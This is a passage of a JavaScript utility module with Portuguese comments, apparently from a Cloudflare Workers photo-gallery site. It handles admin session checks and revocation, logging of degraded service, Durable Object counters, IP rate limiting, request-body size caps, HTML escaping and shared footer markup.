  // único — ver o comentário lá para o que a divergência custava.
  const token = sessionTokenFromRequest(request);
  if (!token) return false;

  const key = `admin_session:${token}`;
  // O registro e o marcador de revogação vêm juntos (uma ida só ao KV), os dois
  // com o cacheTtl mínimo: o padrão do KV é 60 s de cache em cada local, e é
  // nessa janela que um aparelho já revogado ainda passa. Falha de leitura de
  // qualquer um PROPAGA, como a do registro sempre propagou: quem chama
  // responde 503 e o painel falha FECHADO, nunca aberto.
  const [raw, rawCorte] = await Promise.all([
    env.FOTOS.get(key, { cacheTtl: KV_CACHE_TTL_S }),
    env.FOTOS.get(CORTE_DE_SESSOES_KEY, { cacheTtl: KV_CACHE_TTL_S }),
  ]);
  if (!raw) return false;

  // O valor legado `'valid'` (sessão sem metadado, anterior a 2026-08) não
  // passa mais sem as checagens (#197): cai no parse abaixo, é recusado e
  // apagado, como qualquer registro ilegível. Com o teto de 24 h, nenhuma
  // sessão legítima nesse formato existe.
  // createdAt ausente/corrompido, ou qualquer campo de forma inesperada, não
  // pode virar "sessão eterna" nem "sessão sem checagem de inatividade": sem
  // registro confiável, a resposta segura para uma credencial ilegível é
  // recusá-la, não degradar as checagens que dependem dele.
  const rec = parseSessionRecord(raw);
  if (!rec) {
    await env.FOTOS.delete(key).catch(() => {});
    return false;
  }

  const now = Date.now();
  const createdAt = rec.createdAt;
  if (rec.fp && rec.fp !== clientFingerprint(request)) {
    await env.FOTOS.delete(key).catch(() => {});
    return false;
  }
  // Teto absoluto checado no código, não só pelo TTL do KV: um registro
  // reescrito com prazo errado (createdAt corrompido gerava expirationTtl NaN,
  // que a escrita recusa em silêncio) sobreviveria além das 24h sem aviso.
  if (now - createdAt > SESSION_TTL_SECS * 1000) {
    await env.FOTOS.delete(key).catch(() => {});
    return false;
  }
  if (typeof rec.lastSeen === 'number' && now - rec.lastSeen > SESSION_IDLE_SECS * 1000) {
    await env.FOTOS.delete(key).catch(() => {});
    return false;
  }
  // Revogada por "sair dos outros aparelhos" ou pela troca de senha: aberta
  // antes do corte, e não é a sessão de quem o pediu. ANTES da renovação logo
  // abaixo, de propósito — é o `put` dela que ressuscitaria o registro. A conta
  // do hash só roda para quem está antes do corte (raro), não a cada pedido.
  const corte = parseCorte(rawCorte, now);
  if (corte && createdAt < corte.antes && !timingSafeEqual(await sha256Hex(token), corte.exceto)) {
    await env.FOTOS.delete(key).catch(() => {});
    return false;
  }

  // Renovação travada a 1x/10min por sessão, não por requisição: o painel faz
  // várias chamadas por tela e a cota de escrita do KV é 1000/dia.
  if (typeof rec.lastSeen !== 'number' || now - rec.lastSeen > SESSION_REFRESH_SECS * 1000) {
    // TTL renovado acompanha o teto absoluto — senão viraria sessão perpétua.
    const ttl = Math.max(60, Math.round((createdAt + SESSION_TTL_SECS * 1000 - now) / 1000));
    await env.FOTOS.put(key, JSON.stringify({ ...rec, lastSeen: now }), { expirationTtl: ttl })
      .catch(e => noteKvFailure('escrita', e, 'session refresh'));
  }
  return true;
}

// Encerra o painel em todos os aparelhos MENOS o de quem pediu. É a ÚNICA
// implementação: o "Sair dos outros aparelhos" (POST /api/sessions/revoke-others)
// e a troca de senha chamam esta função — uma regra escrita duas vezes é
// corrigida uma vez só.
//
// O marcador vai PRIMEIRO, de propósito: ele é a revogação de verdade. Vale em
// qualquer local, inclusive para o registro que o apagamento ainda não
// alcançou, que o `list` (também eventual) não enxergou ou que uma renovação
// ressuscitou; apagar os registros é a faxina. Se a varredura cair no meio, o
// corte já vale.
//
// Custo: 1 put + 1 list (mais um por 1000 chaves) + 1 delete por sessão, tudo da
// cota de escrita do KV (1000/dia). Falha LANÇA — quem chama decide a resposta —
// e repetir é seguro.
/**
 * @param {Env} env
 * @param {string} tokenAtual o token do pedido: a sessão que fica
 * @returns {Promise<number>} quantas sessões foram encerradas
 */
export async function encerraOutrasSessoes(env, tokenAtual) {
  await env.FOTOS.put(
    CORTE_DE_SESSOES_KEY,
    JSON.stringify({ antes: Date.now(), exceto: await sha256Hex(tokenAtual) }),
    { expirationTtl: CORTE_TTL_SECS },
  );
  const fica = `admin_session:${tokenAtual}`;
  let encerradas = 0;
  // list() pagina (máx. 1000 chaves/página) — o laço cobre o caso de mais
  // sessões que o normal, que é justamente quando isto importa de verdade.
  /** @type {string|undefined} */
  let cursor;
  do {
    /** @type {{ keys: {name: string}[], list_complete: boolean, cursor?: string }} */
    const page = await env.FOTOS.list({ prefix: 'admin_session:', cursor });
    const outras = page.keys.map(k => k.name).filter(nome => nome !== fica);
    await Promise.all(outras.map(nome => env.FOTOS.delete(nome)));
    encerradas += outras.length;
    cursor = page.list_complete ? undefined : page.cursor;
  } while (cursor);
  return encerradas;
}

// Cota de escrita do KV: 1000/dia na conta toda, e passada ela a escrita
// LANÇA. Contadores e rate limit já saíram do KV (Durable Objects, ver
// counters.js); o que ainda grava lá — sessões, projetos, pedidos — precisa
// isolar a recusa onde ela acontece e registrá-la aqui embaixo, em vez de
// deixá-la subir até o catch do roteador como 500.
// ---------------------------------------------------------------------------
// Registro de degradações: um lugar só, para nada falhar calado
// ---------------------------------------------------------------------------
// O site continua entregando foto quando algo quebra — por isso o aviso é
// obrigatório: sem ele, "o site está no ar" vira prova de que está tudo bem.
// Era três registradores separados; agora é um: quem degradar chama
// `noteDegraded`, e /api/healthz relata tudo dentro da janela.
//
// Estado de módulo por isolate, MAIS uma cópia num Durable Object (v3.11.0):
// antes era só por isolate, e a degradação sumia no isolate seguinte — o
// healthz (e o painel de status, que o lê a cada 10 min) quase nunca caía no
// mesmo isolate que viu o defeito, e um problema que durou minutos passava
// invisível. A cópia NÃO usa KV (persistir exigiria a escrita que pode estar
// sendo recusada): vai para a instância `degradacoes` do COUNTER, gravada no
// fim do pedido (`guardaDegradacoes`, em waitUntil), no máximo uma vez por
// rótulo a cada DEGRADED_GRAVA_MS por isolate. O healthz junta as duas listas.
const DEGRADED_TTL_MS = 30 * 60_000;
const DEGRADED_GRAVA_MS = 5 * 60_000;
const DEGRADED_OBJ = 'degradacoes';
/** @type {Map<string, { at: number, detail: string, tipo?: string }>} */
const _degraded = new Map();
/** Rótulos ainda não copiados para o Durable Object. @type {Set<string>} */
const _pendentes = new Set();
/** Quando cada rótulo foi copiado pela última vez, neste isolate. @type {Map<string, number>} */
const _gravadas = new Map();
/** Quando a última cópia falhou (0 = nunca). @type {number} */
let _copiaFalhouEm = 0;
// Com o objeto fora, esperar um pouco antes de tentar de novo: sem isto, no
// pico, cada pedido de cada isolate faria uma chamada extra que falha.
const DEGRADED_ESPERA_FALHA_MS = 30_000;

// `label` é a chave de dedup e o texto exibido no painel — escreva como a
// frase que você quer ler às 2h da manhã: o que quebrou, o que parou.
// Tudo passa por `umaLinha()` antes de virar log/texto de painel: `detail`
// carrega erro de sistema externo e identificadores que não são nossos, e uma
// quebra de linha ali forjaria uma entrada de log inteira.
/**
 * @param {unknown} v
 */
function umaLinha(v) {
  return String(v)
    // Controles C0/C1 e separadores de linha Unicode por código-ponto, não por
    // caractere colado — um intervalo literal aqui fica ilegível no editor.
    // eslint-disable-next-line no-control-regex
    .replace(/[\u0000-\u001f\u007f-\u009f\u2028\u2029]+/g, ' ')
    .trim()
    .slice(0, 160);
}

// Mensagem legível a partir de algo LANÇADO, não necessariamente um Error.
// `catch (e)` entrega `unknown` — string, objeto de lib, ou `undefined` de um
// `throw` sem valor. Ler `.message` direto quebrava justo no caso raro que se
// está tentando registrar. O padrão antigo (`e && e.message ? e.message : e`)
// também mentia: objeto sem `message` virava "[object Object]" no painel.
/**
 * A promessa guardada no isolate nasceu noutro pedido, que já acabou (4.6.0).
 * O Workers não deixa um pedido esperar uma promessa criada por outro: com o
 * flag `handle_cross_request_promise_resolution`, ela rejeita com esta
 * mensagem. Foi o 500 da galeria do FNUSC em 19/11/2026 (`voos` em
 * src/drive.js). Quem compartilha uma promessa entre pedidos pega este erro
 * e faz o trabalho de novo, no próprio pedido.
 * @param {unknown} e
 */
export function ehPromessaDeOutroPedido(e) {
  return /created by a request that has since ended|cross_request_promise/i.test(errMessage(e));
}

/**
 * @param {unknown} err
 * @returns {string}
 */
export function errMessage(err) {
  if (err instanceof Error && err.message) return err.message;
  if (typeof err === 'string' && err) return err;
  if (err && typeof err === 'object') {
    const m = /** @type {{ message?: unknown }} */ (err).message;
    if (typeof m === 'string' && m) return m;
  }
  return String(err);
}

// O TIPO do que foi lançado: é o que o healthz, público, mostra no lugar do
// detalhe (que leva número de conta, usuário IAM e endereço de projeto).
/** @param {unknown} err */
function tipoDoLancado(err) {
  const e = /** @type {any} */ (err);
  if (e && e.name === 'ErroAws' && typeof e.tipo === 'string') return `AWS ${e.tipo.replace(/[^A-Za-z0-9]/g, '').slice(0, 60)}`;
  return err instanceof Error && /^[A-Za-z]{1,40}$/.test(err.name) ? err.name : '';
}

/**
 * @param {string} label
 * @param {string} [detail]
 * @param {unknown} [err] o que foi LANÇADO — pode não ser Error.
 */
export function noteDegraded(label, detail = '', err = null) {
  const rotulo = umaLinha(label);
  const texto = umaLinha(detail);
  const agora = Date.now();
  const tipo = tipoDoLancado(err);
  _degraded.set(rotulo, { at: agora, detail: texto, ...(tipo ? { tipo } : {}) });
  if (agora - (_gravadas.get(rotulo) || 0) >= DEGRADED_GRAVA_MS) _pendentes.add(rotulo);
  console.error(`degradado: ${rotulo}${texto ? ` — ${texto}` : ''}`, err || '');
}

// Mais recente primeiro: numa cascata, a última coisa a quebrar costuma ser a
// consequência, e a primeira, a causa — mas quem olha o painel quer ver o que
// está acontecendo agora.
export function degradedHealth(now = Date.now()) {
  const out = [];
  for (const [label, { at, detail, tipo }] of _degraded) {
    if (now - at > DEGRADED_TTL_MS) continue;
    out.push({ label, detail, ...(tipo ? { tipo } : {}), agoSecs: Math.round((now - at) / 1000) });
  }
  return out.sort((a, b) => a.agoSecs - b.agoSecs);
}

export function resetDegraded() { _degraded.clear(); _pendentes.clear(); _gravadas.clear(); _copiaFalhouEm = 0; }

/**
 * Copia para o Durable Object as degradações novas deste isolate (v3.11.0).
 * Chamada no fim de todo pedido e do cron (src/index.js, em waitUntil); sem
 * nada pendente, não faz chamada nenhuma. Nunca lança, e a falha NÃO vira
 * noteDegraded (seria um laço: a cópia falhando registraria outra cópia).
 * @param {{ COUNTER?: any }} env
 */
export async function guardaDegradacoes(env) {
  if (!_pendentes.size || !env || !env.COUNTER) return;
  const agora = Date.now();
  if (agora - _copiaFalhouEm < DEGRADED_ESPERA_FALHA_MS) return;
  const lista = [];
  for (const label of _pendentes) {
    const d = _degraded.get(label);
    if (d) lista.push({ label, at: d.at, detail: d.detail, tipo: d.tipo });
    _gravadas.set(label, agora);
  }
  _pendentes.clear();
  if (!lista.length) return;
  try {
    await env.COUNTER.get(env.COUNTER.idFromName(DEGRADED_OBJ)).registraDegradacoes(lista, DEGRADED_TTL_MS);
  } catch (e) {
    // Volta para a fila: o próximo pedido tenta de novo.
    for (const d of lista) { _pendentes.add(d.label); _gravadas.delete(d.label); }
    _copiaFalhouEm = Date.now();
    console.error('degradações: a cópia no Durable Object falhou', e);
  }
}

/**
 * As degradações de TODOS os isolates (as do Durable Object juntas com as
 * deste), no formato de degradedHealth(): a mais recente de cada rótulo, as
 * mais novas primeiro. Sem o Durable Object (ou com ele fora), só as deste
 * isolate — como antes. Uma subrequisição.
 * @param {{ COUNTER?: any }} env
 * @param {number} [now]
 */
export async function degradacoesDeTodos(env, now = Date.now()) {
  /** @type {Map<string, { at: number, detail: string, tipo?: string }>} */
  const todas = new Map();
  if (env && env.COUNTER) {
    try {
      const guardadas = await env.COUNTER.get(env.COUNTER.idFromName(DEGRADED_OBJ)).degradacoes(DEGRADED_TTL_MS);
      for (const d of Array.isArray(guardadas) ? guardadas : []) {
        if (d && typeof d.label === 'string' && Number.isFinite(d.at)) todas.set(d.label, { at: d.at, detail: String(d.detail || ''), ...(d.tipo ? { tipo: String(d.tipo) } : {}) });
      }
    } catch (e) {
      console.error('degradações: a leitura do Durable Object falhou', e);
    }
  }
  for (const [label, d] of _degraded) {
    const ja = todas.get(label);
    if (!ja || d.at >= ja.at) todas.set(label, d);
  }
  const out = [];
  for (const [label, { at, detail, tipo }] of todas) {
    if (now - at > DEGRADED_TTL_MS) continue;
    out.push({ label, detail, ...(tipo ? { tipo } : {}), agoSecs: Math.max(0, Math.round((now - at) / 1000)) });
  }
  return out.sort((a, b) => a.agoSecs - b.agoSecs);
}

// Atalho para o caso mais comum: uma operação de KV recusada. `op` não é
// cosmético — uma falha de leitura relatada como escrita mandaria quem
// investiga procurar cota de escrita esgotada, sem nada a ver.
/**
 * @param {'escrita'|'leitura'} op
 * @param {unknown} err
 * @param {string} [context]
 */
export function noteKvFailure(op, err, context = '') {
  const motivo = errMessage(err).slice(0, 120);
  noteDegraded(
    `KV: ${op} recusada`,
    `${context ? `${context} — ` : ''}${motivo}${op === 'escrita' ? ' (se for cota diária, volta na virada UTC)' : ''}`,
    err
  );
}

// ---------------------------------------------------------------------------
// Contadores: um Durable Object para todos, incremento atômico
// ---------------------------------------------------------------------------
// Substituiu a agregação em memória (mapa de pendentes, piso de 1s, trava de
// flush) que existia porque KV não tem incremento atômico e recusa >1
// escrita/s por chave. DO resolve as duas de graça — porquê da troca em
// src/counters.js. Contagem exata mesmo sob rajada, e nada se perde se o
// isolate morrer com incremento pendente — não há pendente.

// Nome fixo: todos os contadores no MESMO objeto — painel lê tudo de uma vez,
// e chamada de DO é subrequisição (50/invocação no plano gratuito). Ver
// src/counters.js.
const COUNTER_OBJ = 'contadores';

/**
 * Superfície RPC usada do Counter, declarada à mão: a inferência sobre
 * `DurableObjectNamespace<Counter>` estoura a profundidade do tsc. Um `any`
 * aqui esconderia justamente os nomes que quebrariam num rename.
 * @typedef {{
 *   increment: (key: string, by?: number, foto?: { slug: string, id: string }) => Promise<number>,
 *   value: (key: string) => Promise<number>,
 *   snapshot: (keys: string[]) => Promise<{ counts: Record<string, number>, missing: string[] }>,
 *   seed: (map: Record<string, unknown>) => Promise<void>,
 *   remove: (keys: string[]) => Promise<void>,
 *   topFotos: (slug: string, desde: string|null, n?: number) => Promise<{ id: string, n: number }[]>,
 *   serie: (desde: string, totais?: string[]) => Promise<{ serie: Record<string, number>, primeiroDia: string, totais: Record<string, number> }>,
 * }} CounterRPC
 */

/**
 * @param {Env} env
 * @returns {CounterRPC}
 */
export function counterStub(env) {
  return /** @type {any} */ (env.COUNTER.get(env.COUNTER.idFromName(COUNTER_OBJ)));
}

// Nunca lança: chamada do caminho de resposta do visitante, onde uma exceção
// viraria 500 numa página que só queria contar uma visita. Devolve a promessa
// para quem não tem `ctx` conseguir aguardá-la.
/**
 * @param {Env} env
 * @param {{ waitUntil?: (p: Promise<any>) => void }|null} ctx
 * @param {string} key
 * @param {number} [by]
 * @param {{ slug: string, id: string }} [foto] download de foto: conta nela na MESMA chamada (#265)
 */
export function bumpCounter(env, ctx, key, by = 1, foto) {
  const work = (async () => {
    try {
      await counterStub(env).increment(key, by, foto);
    } catch (e) {
      noteDegraded('contador não gravado', `${key} (+${by}) — ${umaLinha(errMessage(e)).slice(0, 120)}`, e);
    }
  })();
  if (ctx && typeof ctx.waitUntil === 'function') ctx.waitUntil(work);
  return work;
}

// As mais baixadas do projeto. `dias` ausente/0 = total. Nunca lança.
/**
 * @param {Env} env
 * @param {string} slug
 * @param {number} dias
 * @param {number} [n]
 * @returns {Promise<{ id: string, n: number }[]>}
 */
export async function readTopFotos(env, slug, dias, n = 10) {
  try {
    const desde = dias > 0 ? diaMenos(hojeEmSaoPaulo(), dias - 1) : null;
    return await counterStub(env).topFotos(slug, desde, n);
  } catch (e) {
    noteDegraded('mais baixadas não lidas', `${slug} — ${umaLinha(errMessage(e)).slice(0, 120)}`, e);
    return [];
  }
}

/**
 * @param {Env} env
 * @param {string} key
 */
export async function readCounter(env, key) {
  try {
    return toCount(await counterStub(env).value(key));
  } catch (e) {
    noteDegraded('contador não lido', `${key} — ${umaLinha(errMessage(e)).slice(0, 120)}`, e);
    return 0;
  }
}

// Leitura em LOTE para o painel: uma subrequisição para todos os projetos, não
// duas por projeto — resolve o "Erro ao carregar métricas" a partir de ~24
// projetos. O assentamento (seed) acontece aqui e não dentro do objeto: ler o
// KV lá dentro gastaria a cota de subrequisição DELE, mesmo erro um nível abaixo.
// `legado: false` é para contador que NASCEU no objeto (os downloads da
// galeria): ausente é zero, sem ler o KV — assentar ali seria uma leitura de
// KV por projeto e por abertura do painel, por nada.
/**
 * @param {Env} env
 * @param {string[]} keys
 * @param {{ legado?: boolean }} [opts]
 * @returns {Promise<Record<string, number>>}
 */
export async function readCounters(env, keys, { legado = true } = {}) {
  if (!keys.length) return {};
  try {
    const stub = counterStub(env);
    const { counts, missing } = await stub.snapshot(keys);

    if (missing.length && !legado) {
      for (const k of missing) counts[k] = 0;
    } else if (missing.length) {
      /** @type {Record<string, unknown>} */
      const doKv = {};
      await Promise.all(missing.map(/** @param {string} k */ async k => {
        try { doKv[k] = await env.FOTOS.get(k); } catch { doKv[k] = null; }
      }));
      await stub.seed(doKv);
      for (const k of missing) counts[k] = toCount(doKv[k]);
    }
    return counts;
  } catch (e) {
    noteDegraded('contadores não lidos', `lote de ${keys.length} — ${umaLinha(errMessage(e)).slice(0, 120)}`, e);
    return {};
  }
}

// A série diária inteira desde `desde`, mais os totais pedidos, numa chamada
// só ao objeto (#215). Nunca lança: o painel mostra "sem dados" em vez de 500.
/**
 * @param {Env} env
 * @param {string} desde
 * @param {string[]} [totais]
 * @returns {Promise<{ serie: Record<string, number>, primeiroDia: string, totais: Record<string, number> }>}
 */
export async function readSerie(env, desde, totais = []) {
  try {
    const r = await counterStub(env).serie(desde, totais);
    return { serie: r.serie || {}, primeiroDia: r.primeiroDia || '', totais: r.totais || {} };
  } catch (e) {
    noteDegraded('série diária não lida', umaLinha(errMessage(e)).slice(0, 120), e);
    return { serie: {}, primeiroDia: '', totais: {} };
  }
}

/**
 * @param {Env} env
 * @param {string[]} keys
 */
export async function deleteCounters(env, keys) {
  try {
    await counterStub(env).remove(keys);
  } catch (e) {
    noteDegraded('contadores não apagados', `${keys.join(', ')} — ${umaLinha(errMessage(e)).slice(0, 120)}`, e);
  }
}

// Contador em KV é string; parseInt puro numa corrompida devolve NaN, e
// `String(NaN)` grava "NaN" de volta — envenenando o contador para sempre.
// Estrito de propósito: parseInt sozinho aceita prefixo ("12abc"->12) e
// negativo ("-5"). Contador é inteiro não-negativo ou é lixo — lixo recomeça
// do 0 em vez de carregar sujeira adiante.
//
// Mora aqui, não em index.js, porque utils.js não pode importar de index.js
// (círculo); index.js reexporta.
/**
 * @param {unknown} v
 * @returns {number}
 */
export function toCount(v) {
  if (typeof v === 'number') return Number.isInteger(v) && v >= 0 ? v : 0;
  if (typeof v !== 'string') return 0;
  const s = v.trim();
  if (!/^\d+$/.test(s)) return 0;
  const n = parseInt(s, 10);
  return Number.isSafeInteger(n) ? n : 0;
}

// Rate limit de janela fixa em Durable Object, um objeto por (chave, IP).
// Antes era leitura+escrita separadas em KV — corrida onde duas requisições
// liam a mesma contagem e ambas passavam. Agora checagem+incremento acontecem
// na mesma chamada, serializada pelo runtime.
//
// Falha ABERTO: contabilidade não pode derrubar a entrega de fotos nem
// trancar o dono fora do painel. Falha entra no registro de degradações
// (SECURITY.md).

/**
 * O corpo passou do teto de `lerCorpo`. O roteador (src/index.js) responde 413
 * sem alerta: é o visitante mandando demais, não o site quebrando.
 */
export class CorpoGrandeDemais extends Error {
  /** @param {number} max */
  constructor(max) {
    super(`corpo do pedido acima de ${max} bytes`);
    this.name = 'CorpoGrandeDemais';
    this.max = max;
  }
}

/**
 * Lê o corpo do pedido, no máximo `max` bytes (v5.2.2). `request.json()`,
 * `text()` e `arrayBuffer()` leem tudo o que vier, e o Content-Length é só o
 * que o cliente declara: sem ele (corpo em partes, "chunked"), a conta só
 * existe lendo. Com Content-Length acima do teto, recusa sem ler nada. Sem ele,
 * lê em pedaços e para no primeiro byte além do teto.
 * @param {Request} request
 * @param {number} max
 * @returns {Promise<Uint8Array>}
 */
export async function lerCorpo(request, max) {
  const declarado = request.headers.get('Content-Length');
  const n = declarado === null ? NaN : Number(declarado);
  if (n > max) throw new CorpoGrandeDemais(max);
  if (!request.body) return new Uint8Array(0);
  // Tamanho declarado e dentro do teto: o runtime não entrega mais bytes que
  // o Content-Length, então a leitura de uma vez é segura e não copia nada.
  if (Number.isSafeInteger(n) && n >= 0) {
    const bytes = new Uint8Array(await request.arrayBuffer());
    if (bytes.byteLength > max) throw new CorpoGrandeDemais(max);
    return bytes;
  }
  const leitor = request.body.getReader();
  /** @type {Uint8Array[]} */
  const partes = [];
  let total = 0;
  for (;;) {
    const { done, value } = await leitor.read();
    if (done) break;
    total += value.byteLength;
    if (total > max) {
      leitor.cancel().catch(() => {});
      throw new CorpoGrandeDemais(max);
    }
    partes.push(value);
  }
  if (partes.length === 1) return partes[0];
  const tudo = new Uint8Array(total);
  let pos = 0;
  for (const p of partes) { tudo.set(p, pos); pos += p.byteLength; }
  return tudo;
}

/**
 * O corpo como texto (UTF-8), com o teto de `lerCorpo`.
 * @param {Request} request
 * @param {number} max
 */
export async function lerTexto(request, max) {
  return new TextDecoder().decode(await lerCorpo(request, max));
}

/**
 * O corpo de um formulário (urlencoded ou multipart), com o teto de `lerCorpo`.
 * @param {Request} request
 * @param {number} max
 */
export async function lerFormulario(request, max) {
  const bytes = await lerCorpo(request, max);
  return new Response(bytes, { headers: { 'Content-Type': request.headers.get('Content-Type') || '' } }).formData();
}

/**
 * @param {Env} env
 * @param {string} ip
 * @param {string} key
 * @param {number} limit
 * @param {number} windowSecs
 */
export async function checkRateLimit(env, ip, key, limit, windowSecs) {
  try {
    const id = env.RATELIMIT.idFromName(`${key}:${ipParaLimite(ip)}`);
    return await env.RATELIMIT.get(id).check(limit, windowSecs);
  } catch (e) {
    noteDegraded('rate limit indisponível', `${key} — ${umaLinha(errMessage(e)).slice(0, 120)}`, e);
    return true;
  }
}

// Só olha o limite, sem contar a passagem (RateLimiter.peek). Mesma política
// de falha: ABERTO, com registro no healthz.
/**
 * @param {Env} env
 * @param {string} ip
 * @param {string} key
 * @param {number} limit
 * @param {number} windowSecs
 */
export async function peekRateLimit(env, ip, key, limit, windowSecs) {
  try {
    const id = env.RATELIMIT.idFromName(`${key}:${ipParaLimite(ip)}`);
    return await env.RATELIMIT.get(id).peek(limit, windowSecs);
  } catch (e) {
    noteDegraded('rate limit indisponível', `${key} — ${umaLinha(errMessage(e)).slice(0, 120)}`, e);
    return true;
  }
}

// O mesmo, em balde de fichas (RateLimiter.take): absorve a rajada e devolve
// fichas continuamente, e a recusa diz em quantos segundos tentar de novo.
// Usado onde o público chega junto pelo mesmo IP (o portão do Drive). Mesma
// política de falha: ABERTO, com registro no healthz.
/**
 * @param {Env} env
 * @param {string} ip
 * @param {string} key
 * @param {{ capacity: number, perHour: number }} bucket
 * @returns {Promise<{ ok: boolean, retryAfter: number }>}
 */
export async function takeToken(env, ip, key, bucket) {
  try {
    const id = env.RATELIMIT.idFromName(`${key}:${ipParaLimite(ip)}`);
    return await env.RATELIMIT.get(id).take(bucket.capacity, bucket.perHour);
  } catch (e) {
    noteDegraded('rate limit indisponível', `${key} — ${umaLinha(errMessage(e)).slice(0, 120)}`, e);
    return { ok: true, retryAfter: 0 };
  }
}

// Devolve a ficha que `takeToken` tirou (v3.8.8, RateLimiter.devolve): o que
// ela pagaria não aconteceu. Nunca lança — não devolver só deixa o balde um
// pouco mais vazio, e a falha fica no registro de degradações.
/**
 * @param {Env} env
 * @param {string} ip
 * @param {string} key
 * @param {{ capacity: number, perHour: number }} bucket
 */
export async function devolveToken(env, ip, key, bucket) {
  try {
    const id = env.RATELIMIT.idFromName(`${key}:${ipParaLimite(ip)}`);
    await env.RATELIMIT.get(id).devolve(bucket.capacity, bucket.perHour);
  } catch (e) {
    noteDegraded('rate limit indisponível', `${key} (devolução) — ${umaLinha(errMessage(e)).slice(0, 120)}`, e);
  }
}

// Lease de releitura (item 1g, ver GALERIA_LEASE_S em config.js): true = este
// chamador pode fazer o trabalho caro. Falha ABERTO (Durable Object fora ->
// lê, como antes do lease; o single-flight do isolate ainda segura o bando).
/**
 * @param {Env} env
 * @param {string} chave
 * @param {number} ms
 * @returns {Promise<boolean>}
 */
export async function tomaLease(env, chave, ms) {
  if (!env || !env.RATELIMIT) return true;
  try {
    const id = env.RATELIMIT.idFromName(`lease:${chave}`);
    return await env.RATELIMIT.get(id).lease(ms);
  } catch (e) {
    noteDegraded('lease indisponível', `${umaLinha(errMessage(e)).slice(0, 120)}`, e);
    return true;
  }
}

/** Encurta o lease depois de uma leitura que deu certo (ver RateLimiter.solta). Nunca lança. @param {Env} env @param {string} chave @param {number} ms */
export async function soltaLease(env, chave, ms) {
  if (!env || !env.RATELIMIT) return;
  try {
    await env.RATELIMIT.get(env.RATELIMIT.idFromName(`lease:${chave}`)).solta(ms);
  } catch (e) {
    noteDegraded('lease indisponível', `${umaLinha(errMessage(e)).slice(0, 120)}`, e);
  }
}

/**
 * A chave de limite por IP. Um cliente IPv6 recebe um /64 inteiro do
 * provedor, então contar por endereço completo dava a qualquer um 2^64
 * baldes: o limite do login, do portão do Drive (inclusive o noscript) e dos
 * formulários virava enfeite. O /64 é o que a rede entrega a UM cliente.
 * IPv4 (e IPv4 mapeado em IPv6) segue por endereço.
 * @param {string} ip
 * @returns {string}
 */
export function ipParaLimite(ip) {
  const s = String(ip || '').trim().toLowerCase();
  // Só endereço IPv6 de verdade vira /64. Chave que não é IP e tem ':' (a trava
  // `global:<slug>` da prévia e da editora) passa igual: antes ela virava
  // '0:e::/64' e todos os álbuns que começam parecido dividiam um contador.
  if (!s.includes(':') || !/^[0-9a-f:.]+$/.test(s)) return s;
  const v4 = s.match(/^::ffff:(\d{1,3}(?:\.\d{1,3}){3})$/);
  if (v4) return v4[1];
  const [cabeca, cauda] = s.split('::');
  const a = cabeca ? cabeca.split(':') : [];
  const b = cauda ? cauda.split(':') : [];
  const grupos = cauda === undefined ? a : [...a, ...Array(Math.max(0, 8 - a.length - b.length)).fill('0'), ...b];
  return grupos.slice(0, 4).map(g => (parseInt(g, 16) || 0).toString(16)).join(':') + '::/64';
}

/**
 * @param {unknown} str
 */
export function escape(str) {
  if (str === null || str === undefined) return '';
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;');
}

/**
 * JSON para dentro de um <script>. `<` e `>` viram \u003c / \u003e: o valor
 * para o JS é o mesmo, mas um `</script>` ou `<!--` vindo de dado (título de
 * projeto, backup restaurado) não fecha nem desvia o bloco. Era uma regra
 * escrita em cinco lugares, e o sexto (EVENT_TITLE) ficou sem ela.
 * @param {unknown} v
 * @returns {string}
 */
export function jsonParaScript(v) {
  return JSON.stringify(v).replace(/</g, '\\u003c').replace(/>/g, '\\u003e');
}

// Campos e botões não herdam a fonte da página sozinhos: saíam em Arial, e a caixa
// de mensagem em letra de máquina. E o Safari do iPhone dá zoom na página inteira ao
// tocar num campo com letra menor que 16 px, e não volta: no toque, todos têm 16 px
// (6.23.0).
export const CAMPOS_CSS = 'button,input,select,textarea{font-family:inherit}@media(pointer:coarse){input,select,textarea{font-size:16px!important}}';

// CSS do rodapé comum (links legais, direitos e a marca): uma cópia só, para as
// páginas não divergirem. Tracking normal, um peso, tamanhos da escala (13/12)
// e alvo de toque de 44px. Usa as variáveis de cada página (--footer-link).
export const FOOTER_CSS = `
    .footer-actions-legal{display:flex;align-items:center;gap:0 1.25rem;flex-wrap:wrap;justify-content:center}
    .legal-link{display:inline-flex;align-items:center;min-height:44px;color:var(--footer-link);font-size:.8125rem;font-weight:400;letter-spacing:0;text-decoration:none;transition:color .2s}
    .legal-link:hover{color:var(--text)}
    .footer-copyright{font-size:.75rem;font-weight:400;color:var(--footer-link);letter-spacing:0;text-align:center;width:100%;margin-top:.5rem}
    .footer-copyright a{display:inline;min-height:0;color:inherit;font-size:inherit;letter-spacing:inherit;text-decoration:underline;text-underline-offset:.18em}`;

// Rodapé compartilhado por toda página pública, para não divergir conforme
// links são adicionados. Ano calculado em runtime (páginas renderizam por
// requisição, sem passo de build). "Privacidade"/"Termos" viraram um único
// link "Legal" -> /legal, de onde os dois continuam a um clique — o rodapé
// tinha 6 links competindo por atenção.
//
// Já teve um parâmetro `extra`, para a página de projeto encaixar mais um link
// nesta mesma linha. Ele existia por um único chamador — o "Ver tour
// novamente" — e saiu junto com o tour: um ponto de extensão sem ninguém que o
// use é convite para o rodapé voltar a divergir página a página, que é
// exatamente o que esta função existe para impedir.
//
// O nome completo leva a lucafchala.com (6.18.0): é o texto que o buscador
// liga à página da pessoa, e antes ele não aparecia em página nenhuma daqui
// fora dos documentos legais.
export function footerLegalLinksHTML(base = '') {
  const year = new Date().getFullYear();
  // `base` (v3.8.1): no domínio de um álbum (entrenos2026.com), as páginas do
  // site abrem no próprio fotos.lucafchala.com, com a marca e a navegação dele.
  return `
    <div class="footer-actions-legal">
      <a href="${base}/sobre" class="legal-link">Sobre</a>
      <a href="${base}/equipamentos" class="legal-link">Equipamento</a>
      <a href="${base}/suporte" class="legal-link">Suporte</a>
      <a href="${base}/legal" class="legal-link">Legal</a>
      <a href="https://github.com/lucafchala/fotos" target="_blank" rel="noopener" class="legal-link">Código-fonte</a>
    </div>
    <p class="footer-copyright">© ${year} <a href="https://lucafchala.com/" rel="author">Luca Ferriani Chala</a>. Todos os direitos reservados.</p>`;
}

// Botão de crédito do Instagram, usado duas vezes na página de projeto (seção
// de créditos + guia do modal do Drive). Ícone de traço único na cor do texto.
